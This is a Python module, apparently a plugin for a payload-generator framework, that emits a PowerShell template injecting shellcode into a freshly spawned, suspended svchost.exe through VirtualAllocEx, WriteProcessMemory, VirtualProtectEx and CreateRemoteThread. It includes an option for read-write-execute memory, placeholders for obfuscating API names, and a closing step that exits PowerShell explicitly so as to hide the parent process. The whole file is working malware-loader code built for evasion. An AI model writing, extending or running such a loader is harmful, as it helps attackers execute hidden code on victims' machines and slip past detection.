from string import Template

class spawnandinject:
    def __init__(self, arguments):
        self.memoryPermission = '0x20'
        self.target = 'C:\\\\windows\\\\system32\\\\svchost.exe'
        if 'perm' in arguments:
            if arguments['perm'] == 'rwx':
                self.memoryPermission = '0x40'
        if 'target' in arguments:
            self.target = arguments['target'].replace('\\','\\\\')

    def imports(self) -> list[str]:
        return []

    def compilerOptions(self) -> list[str]:
        return []
    
    def codeblocks(self) -> str:
        return """
"""

    def template(self) -> str:
        return Template("""
    {transformers}

    $startupInformation = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(104)
    $processInformation = [System.Runtime.InteropServices.Marshal]::AllocHGlobal(24)
    {RtlZeroMemory}($startupInformation, 104)
    {RtlZeroMemory}($processInformation, 24)
    [System.Runtime.InteropServices.Marshal]::WriteInt32($startupInformation, 104)
    $cmd = [System.Runtime.InteropServices.Marshal]::StringToHGlobalUni("$target")
    $result = {CreateProcessW}([IntPtr]::Zero, $cmd, [IntPtr]::Zero, [IntPtr]::Zero, $false, 0x4, [IntPtr]::Zero, [IntPtr]::Zero, $startupInformation, $processInformation)

    # Obtain the required handles from the PROCESS_INFORMATION structure
    $hProcess = [System.Runtime.InteropServices.Marshal]::ReadIntPtr($processInformation)

    $address = {VirtualAllocEx}($hProcess, [IntPtr]::Zero, $shellcode.Length, 0x3000, 0x4)
    {WriteProcessMemory}($hProcess, $address, $shellcode, $shellcode.Length, [IntPtr]::Zero)
    $oldProtect = [uint32]0
    $result = {VirtualProtectEx}($hProcess, $address, $shellcode.Length, $memoryPermission, [ref]$oldProtect)

    $thread = {CreateRemoteThread}($hProcess, 0, [IntPtr]::Zero, $address, [IntPtr]::Zero, 0, [IntPtr]::Zero)
    {WaitForSingleObject}($thread, 500)
    {CloseHandle}($thread)

    [System.Runtime.InteropServices.Marshal]::FreeHGlobal($startupInformation)
    [System.Runtime.InteropServices.Marshal]::FreeHGlobal($processInformation)
    [System.Runtime.InteropServices.Marshal]::FreeHGlobal($cmd)
    # Close powershell to remove it as the parent of svchost.exe
    exit
""").safe_substitute(target=self.target, memoryPermission=self.memoryPermission)